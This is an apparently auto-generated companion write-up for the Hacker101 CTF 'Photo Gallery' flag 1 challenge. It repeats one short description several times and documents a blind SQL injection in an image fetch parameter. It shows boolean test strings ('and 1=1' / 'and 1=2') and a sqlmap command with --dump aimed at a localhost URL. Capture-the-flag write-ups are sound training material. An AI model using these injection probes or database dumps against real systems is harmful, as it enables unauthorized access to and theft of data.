# Photo Gallery - FLAG1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-15E50A2938AB8940`
> Repository: testert1ng/hacker101-ctf
> Original path: photo_gallery/flag1/README.md
> Source: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/photo_gallery/flag1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hacker 101 CTF
**Difficulty:** 

## Description

The image link looks like injectable http://127.0.0.1/xxxxxxxxxx/fetch?id=1 Tried with the following 1=1 works but 1=2 does not and shows some error.

## Concept

The image link looks like injectable http://127.0.0.1/xxxxxxxxxx/fetch?id=1 Tried with the following 1=1 works but 1=2 does not and shows some error.

## Objective

Reproduce the documented solution for Photo Gallery - FLAG1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 0x01 Check Image Source
- 0x02 Blind Injection

## Tools

sqlmap, python

## Phases

### exploitation: 0x01 Check Image Source

The image link looks like injectable http://127.0.0.1/xxxxxxxxxx/fetch?id=1 Tried with the following 1=1 works but 1=2 does not and shows some error.

Documented artifact:
fetch?id=1 and 1=1
fetch?id=1 and 1=2

**Expected:** shows some error.

### exploitation: 0x02 Blind Injection

Do it with SqlMap.

```bash
python sqlmap.py -u http://127.0.0.1/xxxxxxxxxx/fetch?id=1 --dump
```

## Source

- Repository: `testert1ng/hacker101-ctf`
- Path: `photo_gallery/flag1/README.md`
- Commit: `dabdea75ac6d72ae5796e5809f4a9330ff9ec301`
- URL: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/photo_gallery/flag1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
